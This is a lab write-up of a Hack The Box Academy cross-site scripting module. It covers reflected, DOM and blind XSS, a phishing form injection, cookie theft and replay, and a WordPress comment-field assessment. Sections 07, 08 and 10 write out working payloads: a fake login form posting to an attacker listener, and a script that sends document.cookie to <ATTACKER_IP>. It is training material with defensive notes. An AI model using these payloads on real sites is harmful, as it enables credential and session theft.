| Field | Value |
|---|---|
| Author | NeroPQ — NERO.SEC |
| Platform | Hack The Box Academy |
| Module | Cross-Site Scripting (XSS) — Module ID 103 |
| Official URL | https://academy.hackthebox.com/app/module/103 |
| Difficulty | Not verified |
| Category | Web Application Security |
| Report date | 2026-11-25 |
| Classification | Educational lab write-up (public portfolio) |
| Publication status | Draft — not approved for publication |

> **Evidence-integrity note.** Every screenshot in this report is a real capture from the author's own lab session on 24 November 2026. Flags, captured cookie values and the captured victim password are blacked out; originals were not modified and are kept privately. Any section, command or result that has no matching screenshot is labelled `EVIDENCE PENDING` or `Concept only` and is not presented as something that was executed.

## Table of Contents

- [Overview](#overview)
- [Learning Objectives](#learning-objectives)
- [Environment and Evidence Boundaries](#environment-and-evidence-boundaries)
- [01. Introduction to XSS](#01-introduction-to-xss)
- [02. Stored XSS](#02-stored-xss)
- [03. Reflected XSS](#03-reflected-xss)
- [04. DOM XSS](#04-dom-xss)
- [05. XSS Discovery](#05-xss-discovery)
- [06. Defacing](#06-defacing)
- [07. Phishing](#07-phishing)
- [08. Session Hijacking](#08-session-hijacking)
- [09. XSS Prevention](#09-xss-prevention)
- [10. Skills Assessment](#10-skills-assessment)
- [Troubleshooting](#troubleshooting)
- [Results and Evidence](#results-and-evidence)
- [Security Implications](#security-implications)
- [Lessons Learned](#lessons-learned)
- [References](#references)

## Overview

This report documents the Hack The Box Academy module **Cross-Site Scripting (XSS)** as a single write-up. It follows the module's progression: what XSS is, the three classes (stored, reflected, DOM), how to discover injectable parameters, and three exploitation scenarios — defacement, credential phishing through an injected login form, and session hijacking with a blind XSS payload — before applying everything in the Skills Assessment against a WordPress blog.

The practical work focuses on the techniques that were actually performed in lab: confirming reflected and DOM injection with a cookie-reading payload, identifying the vulnerable `email` parameter of a registration form, building a phishing form that exfiltrates credentials to a listener, using a blind XSS callback to steal an administrator cookie, and reusing that cookie to take over an administrator session.

## Learning Objectives

- Distinguish stored, reflected and DOM-based XSS by where the payload is stored, where it is processed, and whether the server sees it.
- Find the vulnerable input among several parameters by testing one parameter at a time.
- Choose a payload that fits the sink (`<script>` versus an event-handler such as `onerror`).
- Break out of an HTML attribute or tag and rewrite the page with `document.write()` to build a phishing form.
- Run a blind XSS attack with a per-field callback and a cookie-exfiltration script.
- Hijack a session by setting a stolen cookie in the browser.
- Explain how input sanitisation, output encoding, cookie flags and Content-Security-Policy break these attacks.

## Environment and Evidence Boundaries

| Item | Detail |
| --- | --- |
| Attacker host | Hack The Box Pwnbox (Parrot OS, hostname `pwnbox7`), Firefox with Developer Tools |
| Network | HTB VPN (`tun0`); the attacker address is written as `<ATTACKER_IP>` in this report |
| Listeners | `nc -lvnp <port>` and `python3 -m http.server 8000` |
| Targets | Hack The Box Academy instances (`2Do` to-do app, registration form, `/phishing`, `/hijacking`, `/assessment` WordPress blog). Instance addresses change on every spawn, so they are not meaningful after the session |
| Session date | 24 November 2026 |
| Redactions | Flags, captured cookie values and the captured victim password |

**Section coverage.** The section list below was reconstructed from the module and should be checked against the official syllabus before publication.

| # | Section | Documentation status |
| --- | --- | --- |
| 01 | Introduction to XSS | Concept only |
| 02 | Stored XSS | Partial — cookie properties captured; payload-execution screenshot `EVIDENCE PENDING` |
| 03 | Reflected XSS | Documented with evidence |
| 04 | DOM XSS | Documented with evidence |
| 05 | XSS Discovery | Documented with evidence |
| 06 | Defacing | Concept only — `EVIDENCE PENDING` |
| 07 | Phishing | Documented with evidence |
| 08 | Session Hijacking | Documented with evidence (injected field unverified) |
| 09 | XSS Prevention | Concept only |
| 10 | Skills Assessment | Documented with evidence |

## 01. Introduction to XSS

### Concept

Cross-Site Scripting is a vulnerability where an application places attacker-controlled data into a page without neutralising it, so the victim's browser executes it as script in the origin of the vulnerable site. Because the script runs with the site's origin, it can read anything JavaScript can reach on that origin (the DOM, `document.cookie`, local storage) and can act as the user.

| Type | Where the payload lives | Persistence | Server involved |
| --- | --- | --- | --- |
| Stored | Back-end storage (database, file) | Persistent, hits every visitor | Yes |
| Reflected | The request (query string or body) echoed in the response | Non-persistent, needs a crafted link | Yes |
| DOM-based | Client-side source (for example the URL fragment) written to a sink | Non-persistent | No — processed in the browser |

### Evidence

Concept only. No lab was run for this section.

## 02. Stored XSS

### Concept

In stored XSS the payload is saved by the application and served back to anyone who loads the affected page. The usual way to confirm it is to submit a payload, reload the page without resubmitting, and see whether it still executes. Stored XSS has the widest impact because the victim needs no crafted link.

### Case study: 2Do to-do application

The module's `2Do` application keeps submitted tasks. The captured screenshot shows the cookie that the application sets, inspected in the browser's Storage panel.

![Firefox Storage panel on the 2Do application showing one cookie named "cookie" with HttpOnly false, Secure false, SameSite None, path "/" and session expiry; the value is blacked out](/writeups/evidence/htb-cross-site-scripting/02-stored-xss/storage-cookie-flags.png "Figure 1 — The 2Do application's cookie in the Storage panel. The value is redacted.")

### Interpretation

The cookie is set with **`HttpOnly: false`**, **`Secure: false`** and **`SameSite: None`**. Because `HttpOnly` is false, JavaScript on the page can read it through `document.cookie`, which is exactly what makes it a target for any XSS vulnerability in the same origin.

The screenshot shows the cookie properties only. A screenshot of the stored payload executing on page load is `EVIDENCE PENDING`.

### Defensive perspective

Set `HttpOnly` and `Secure` on session cookies, sanitise input before storing it, and encode output when rendering stored values.

## 03. Reflected XSS

### Concept

A reflected payload travels in the request and is echoed by the server in the response. Nothing is stored, so the attacker has to get the victim to open a crafted URL. A quick way to tell it apart from stored XSS is that the payload disappears when the page is loaded without the parameter.

### Case study: `task` parameter on the 2Do application

The application reflects the `task` query parameter. The cookie-reading payload was supplied directly in the URL:

```text
http://<TARGET>/index.php?task=<script>alert(document.cookie)</script>
```

The page loads, the script runs and the browser shows an alert box containing the cookie.

![Firefox on the 2Do application at index.php?task=<script>alert(document.cookie)</script> with an alert dialog; the alert text is blacked out](/writeups/evidence/htb-cross-site-scripting/03-reflected-xss/alert-document-cookie.png "Figure 2 — Reflected XSS: the task parameter executes and the alert shows document.cookie. The cookie value is redacted.")

### Interpretation

The alert content has the form `cookie=<value>`, so the cookie name is `cookie` and it is readable from JavaScript. Replacing `alert(document.cookie)` with an exfiltration routine would turn this from a proof of concept into session theft, as shown in section 08.

### Defensive perspective

Encode the reflected value for the HTML context (`htmlspecialchars` in PHP) and reject unexpected characters in the parameter.

## 04. DOM XSS

### Concept

DOM XSS never reaches the server. A client-side script reads an attacker-controlled **source** such as `location.hash` and writes it to a dangerous **sink** such as `innerHTML` or `document.write()`. Since the URL fragment (`#...`) is not sent in the HTTP request, server-side filters cannot see it.

Inserting a `<script>` tag through `innerHTML` does not execute it, so DOM payloads use an element with an event handler instead, such as `<img src="" onerror=...>`. This is a known browser behaviour of `innerHTML`, not a result observed in a screenshot.

### Case study: `#task=` fragment

```text
http://<TARGET>/#task=<img src="" onerror=alert(document.cookie)>
```

The `img` element is inserted into the page, its empty `src` fails to load, the `onerror` handler runs, and the cookie is shown.

![Firefox on the 2Do application at /#task=<img src="" onerror=alert(document.cookie)> with an alert dialog; the alert text is blacked out](/writeups/evidence/htb-cross-site-scripting/04-dom-xss/img-onerror-alert-cookie.png "Figure 3 — DOM XSS through the URL fragment using an onerror handler. The cookie value is redacted.")

### Interpretation

The payload sits after `#`, so the browser does not send it to the server — the Network tab would show no request carrying it. That confirms the vulnerability is DOM-based rather than reflected.

### Defensive perspective

Avoid `innerHTML` and `document.write()` with untrusted data. Use `textContent`, or sanitise with a vetted library such as DOMPurify before inserting HTML.

## 05. XSS Discovery

### Concept

Discovery means finding which input reaches an unsafe output. Approaches covered by the module:

- **Automated scanners** — for example XSStrike and the active scanners in Burp Suite and OWASP ZAP.
- **Manual payload testing** — inject known payloads into each parameter one at a time and watch for execution.
- **Code review** — trace sources to sinks in the HTML and JavaScript.

Testing one parameter at a time is the key habit: when every field carries a payload, a hit cannot be attributed.

### Case study: registration form

The form has four fields — full name, username, password and e-mail — and submits them as GET parameters. The payload was placed in one parameter while the others held the value `test`:

```text
http://<TARGET>/?fullname=test&username=test&password=test&email=<script>alert(1)</script>
```

An alert box with `1` appeared.

![Firefox showing an alert dialog with the text 1 on a page whose URL has fullname=test, username=test, password=test and email=<script>alert(1)</script>](/writeups/evidence/htb-cross-site-scripting/05-xss-discovery/email-parameter-alert.png "Figure 4 — The payload placed in email executes; the other parameters are plain test.")

### Interpretation

| Question | Finding |
| --- | --- |
| Vulnerable parameter | `email` |
| Type of XSS | Reflected |

The payload travels in the GET request, is echoed back immediately, and is not kept on the server, so it is reflected. Stored XSS would still fire when the page is reloaded without the parameter, and DOM XSS would not involve a server request.

### Defensive perspective

Validate every parameter, not only the ones that look dangerous, and encode output regardless of validation.

## 06. Defacing

### Concept

A defacement payload changes how the vulnerable page looks for every visitor of a stored XSS. The module covers three DOM properties:

```javascript
document.body.style.background = "#141d2b";               // background colour
document.title = "Example title";                          // tab title
document.getElementsByTagName("body")[0].innerHTML = "...";  // replace the whole page
```

The snippets above are reference code from the module's technique, not commands that were run in this lab.

### Evidence

`EVIDENCE PENDING` — no screenshot of a defacement lab exists in the evidence set.

### Defensive perspective

Defacement is a visible symptom of stored XSS, so it is prevented by the same controls as the underlying flaw: input sanitisation, output encoding and a restrictive Content-Security-Policy.

## 07. Phishing

### Concept

XSS can rewrite the page so that a convincing login form appears on the legitimate domain. The form posts to a listener the attacker controls, so the victim sees a trusted address in the browser while their credentials leave the site. The steps are:

1. Find an injectable parameter and a payload that executes.
2. Use `document.write()` to add a login form that posts to the attacker's server.
3. Remove the original page element so only the fake form remains.
4. Comment out any leftover HTML.
5. Send the crafted URL to the victim and capture the request.

### Step 1 — Find a working payload

The Image URL form (`/phishing`) reflects the `url` parameter inside an `<img>` tag. Closing the tag first lets a script run:

```text
'><script>alert(1)</script>
```

![Firefox on /phishing/index.php with url='><script>alert(1)</script> showing an alert dialog containing 1](/writeups/evidence/htb-cross-site-scripting/07-phishing/img-tag-breakout-alert.png "Figure 5 — The url parameter breaks out of the img tag and the script runs.")

### Step 2 — Prepare a listener

A listener on port 80 failed because the port was already in use:

![Terminal showing ip a show tun0 output followed by the error "nc: Address already in use" when starting nc on port 80](/writeups/evidence/htb-cross-site-scripting/07-phishing/nc-port-80-in-use.png "Figure 6 — nc on port 80 fails with 'Address already in use'.")

Rather than hunt for the process holding port 80, the listener was moved to port 8000:

```bash
ip a show tun0          # note the tun0 address
nc -lvnp 8000
```

### Step 3 — Inject the login form

```text
'><script>document.write('<h3>Please login to continue</h3><form action=http://<ATTACKER_IP>:8000><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--
```

| Part | Purpose |
| --- | --- |
| `'>` | Close the attribute and the `<img>` tag |
| `document.write(...)` | Insert a heading and a login form whose `action` is the attacker's listener |
| `document.getElementById('urlform').remove()` | Remove the original Image URL form so only the fake form is left |
| `<!--` | Comment out the remaining original HTML |

The payload was tested on the author's own browser first: the fake form replaced the original, and submitting `test` / `test` produced a request on the listener.

![Firefox showing the injected "Please login to continue" form with a username and password field next to a terminal where nc received GET /?username=test&password=test&submit=Login](/writeups/evidence/htb-cross-site-scripting/07-phishing/fake-login-form-listener-test.png "Figure 7 — The injected form is displayed and the listener receives GET /?username=test&password=test&submit=Login.")

### Step 4 — Deliver the URL to the victim

The full URL was percent-encoded (spaces, quotes, `<`, `>`) and submitted at `/phishing/send.php`. The page reported **"Issue in sending URL!"**, yet the listener received a request from the target host with the user-agent `HTBXSS/1.0`, which identifies the simulated victim:

![send.php page showing "Issue in sending URL!" next to a terminal where nc received GET /?username=admin&password=<redacted>&submit=Login from the target host with User-Agent HTBXSS/1.0](/writeups/evidence/htb-cross-site-scripting/07-phishing/send-php-victim-request.png "Figure 8 — The victim's credentials arrive on the listener even though send.php shows an error. The password is redacted.")

### Step 5 — Use the credentials

The captured username and password were used at `/phishing/login.php`, which displayed the administrator view and the lab flag (redacted):

![Phishing lab login.php after authentication, showing a Logout button and a blacked-out flag](/writeups/evidence/htb-cross-site-scripting/07-phishing/admin-login-result.png "Figure 9 — Authenticated at /phishing/login.php with the captured credentials. Flag redacted.")

### Interpretation

The error message on `send.php` is not a reliable indicator of delivery; the listener log is the source of truth. The attack works because the injected form is served from the trusted origin, so a victim has no address-bar cue to distrust it.

### Defensive perspective

Encode reflected input, set a Content-Security-Policy with `form-action 'self'` to stop forms posting to external hosts, and train users to be suspicious of unexpected re-login prompts.

## 08. Session Hijacking

### Concept

When the injectable field is only displayed to an administrator later (a registration or comment review queue), the attacker cannot see the result. This is **blind XSS**. The payload loads a script from the attacker's server; when an administrator opens the entry, the script runs in the administrator's browser and sends their cookie to the attacker.

### Step 1 — Identify the vulnerable field with a unique callback

Each field gets a payload that requests a different path from the attacker's web server. The path that appears in the server log identifies which field was injectable:

```text
"><script src=http://<ATTACKER_IP>:8000/<field-label>></script>
```

### Step 2 — Serve the exfiltration script

```bash
mkdir ~/xss && cd ~/xss
echo "new Image().src='http://<ATTACKER_IP>:8000/?c='+document.cookie;" > script.js
for f in <field-labels>; do cp script.js $f; done
python3 -m http.server 8000
```

The script file is copied under each field label so that a request for the label both identifies the field and runs the exfiltration code. `new Image().src = ...` triggers a GET request carrying `document.cookie` in the query string.

### Step 3 — Submit and wait for the administrator

The registration form answers with "Thank you for registering. An Admin will review your registration request." The server log then showed a request for the label path followed by a request carrying the cookie:

![Browser showing the registration confirmation message next to a terminal running python3 -m http.server; the log shows a GET for a label path followed by GET /?c=cookie=<redacted>](/writeups/evidence/htb-cross-site-scripting/08-session-hijacking/blind-xss-callback-log.png "Figure 10 — Blind XSS callback: the label request and then the exfiltrated cookie. The cookie value and an earlier password line are redacted.")

> **Evidence gap.** The label used in this capture was `fullname`, but the address bar is truncated after `email=`, so the form field that actually carried the payload cannot be confirmed from the screenshot. `EVIDENCE PENDING`.

### Step 4 — Reuse the cookie

In the Firefox Storage panel for `/hijacking/`, a cookie with the captured **name** and **value** was added (path `/`), and `/hijacking/login.php` was reloaded. The page changed from the login form to "Welcome Back Admin":

![hijacking/login.php showing "Welcome Back Admin" and a Logout button with the flag blacked out](/writeups/evidence/htb-cross-site-scripting/08-session-hijacking/admin-session-result.png "Figure 11 — Administrator session established by replaying the stolen cookie. Flag redacted.")

### Interpretation

The administrator's session identifier is the only secret the application checks, so possessing the cookie is equivalent to logging in. The exfiltration worked because the cookie was readable through `document.cookie`.

### Defensive perspective

Mark session cookies `HttpOnly` so scripts cannot read them, bind sessions to additional context where practical, and use a Content-Security-Policy that blocks scripts from untrusted hosts.

## 09. XSS Prevention

### Concept

Prevention applies at the front end, the back end and the server configuration:

| Layer | Control |
| --- | --- |
| Input | Validate type, format and length; reject unexpected characters; sanitise HTML with a vetted library such as DOMPurify |
| Output | Encode data for its context (HTML body, attribute, JavaScript, URL) — for example `htmlspecialchars` in PHP |
| DOM | Prefer `textContent` over `innerHTML`; avoid `document.write()` and `eval()` with untrusted data |
| Cookies | `HttpOnly`, `Secure` and a suitable `SameSite` value |
| Headers | Content-Security-Policy; HTTPS everywhere |
| Perimeter | A web application firewall as an additional layer, not a substitute for fixing the flaw |

### Evidence

Concept only. No lab was run for this section.

## 10. Skills Assessment

### Scenario

The assessment target is a WordPress blog called *Security Blog* at `/assessment/`. Comments must be approved by an administrator, which makes the comment form a blind XSS candidate. The goal was to read the value of the `flag` cookie.

### Approach

1. Open the single post (`/assessment/index.php/2021/06/11/welcome-to-security-blog/`) and locate the comment form with the fields Comment, Name, Email and Website.
2. Start the web server and prepare one script file per field:

   ```bash
   cd ~/xss
   echo "new Image().src='http://<ATTACKER_IP>:8000/?c='+document.cookie;" > script.js
   for f in comment name email website; do cp script.js $f; done
   python3 -m http.server 8000
   ```

3. Fill the other fields with plain values (`test`, `test@test.com`) and put the payload in the Website field:

   ```text
   "><script src=http://<ATTACKER_IP>:8000/website></script>
   ```

4. Submit the comment and wait for the administrator review.

![WordPress comment form with the Website field containing the script payload, next to a terminal where the web server log shows GET /website followed by GET /?c= with a cookie string; the flag value is blacked out](/writeups/evidence/htb-cross-site-scripting/10-skills-assessment/website-field-payload-and-callback.png "Figure 12 — Website field payload and the resulting callback. The flag value is redacted.")

### Result

The log shows two requests one second apart: first `GET /website`, which proves the payload was loaded by a browser reviewing the comment, then `GET /?c=...`, which carries the full cookie string. That string contains `wordpress_test_cookie`, `wp-settings-time-2` and the **`flag`** cookie requested by the assessment. The flag value is not reproduced here.

### Interpretation

| Item | Finding |
| --- | --- |
| Vulnerable input | Website field of the WordPress comment form |
| Class | Blind (stored) XSS — executes when an administrator reviews the comment |
| Impact | The administrator's cookies, including `flag`, were readable by JavaScript and sent to the attacker |

### Defensive perspective

Escape the comment author URL on output, restrict it to valid `http`/`https` URLs, and keep cookies `HttpOnly` so the reviewing administrator's session cannot be read by injected script.

## Troubleshooting

| Symptom | Cause | Resolution |
| --- | --- | --- |
| `nc: Address already in use` on port 80 | Another process already listens on port 80 | Use another port such as 8000 and set the form `action` to match (Figure 6) |
| `send.php` shows "Issue in sending URL!" | The status message does not reflect delivery | Check the listener log for the victim's request (Figure 8) |
| `<script>` in a DOM sink does nothing | `innerHTML` does not execute inserted script tags | Use an event-handler payload such as `<img src="" onerror=...>` (section 04) |
| Browser blocks `alert()` in a cross-origin frame | Browser restriction on dialogs from frames | Use a payload with a visible effect that does not depend on a dialog, such as `print()` (module reference; not observed here) |
| Reloading after setting the cookie still shows the login form | Cookie name or value differs from the captured one, or the page was not reloaded | Re-copy the exact name and value, keep path `/`, then reload. During the lab the captured value was also placed in a `PHPSESSID` entry by mistake; only the cookie with the captured name is needed (no screenshot of this in the evidence set) |

## Results and Evidence

| Section | Objective | Result | Evidence |
| --- | --- | --- | --- |
| 02 Stored XSS | Understand stored payload persistence | Cookie properties recorded: `HttpOnly` false, `Secure` false | Figure 1 — payload execution `EVIDENCE PENDING` |
| 03 Reflected XSS | Read the cookie through a reflected payload | Alert displayed the cookie | Figure 2 |
| 04 DOM XSS | Read the cookie through the URL fragment | Alert displayed the cookie | Figure 3 |
| 05 XSS Discovery | Identify vulnerable parameter and type | `email`, Reflected | Figure 4 |
| 06 Defacing | Rewrite page content | Not performed | `EVIDENCE PENDING` |
| 07 Phishing | Capture the victim's credentials and log in | Credentials captured and used; flag obtained | Figures 5–9 |
| 08 Session Hijacking | Steal the admin cookie and reuse it | Admin session established; flag obtained | Figures 10–11 (injected field unverified) |
| 10 Skills Assessment | Read the `flag` cookie via blind XSS | Cookie string captured; flag obtained | Figure 12 |

## Security Implications

- **Script execution equals the user's privileges.** Anything JavaScript can read on the origin — here the session cookie — is exposed.
- **`HttpOnly` is the cheapest defence against cookie theft.** All cookies observed in this lab were readable from JavaScript.
- **Blind XSS is invisible to the attacker and the developer.** Payloads submitted into review queues run later, in a privileged context, so testing must account for delayed callbacks.
- **Trusted origin defeats user suspicion.** An injected form on the real domain is far more convincing than a look-alike site.
- **Client-side sinks matter.** DOM XSS bypasses server-side validation because the data never reaches the server.

## Lessons Learned

- Test one parameter at a time; otherwise the injectable field cannot be attributed.
- Choose the payload to fit the sink — `<script>` for reflected output, event handlers for `innerHTML`.
- Use the listener log, not the application's status message, to confirm delivery.
- Give each callback path a unique label so a blind XSS hit identifies its source.
- Record the exact field and parameter for every injection — one screenshot in this report lacks that detail.
- Redact flags, credentials and cookies before publishing evidence.

## References

- Hack The Box Academy — Cross-Site Scripting (XSS): https://academy.hackthebox.com/app/module/103
- OWASP — Cross Site Scripting (XSS): https://owasp.org/www-community/attacks/xss/
- OWASP — Cross Site Scripting Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- MDN — Content Security Policy (CSP): https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
- MDN — Using HTTP cookies (`HttpOnly`, `Secure`, `SameSite`): https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies
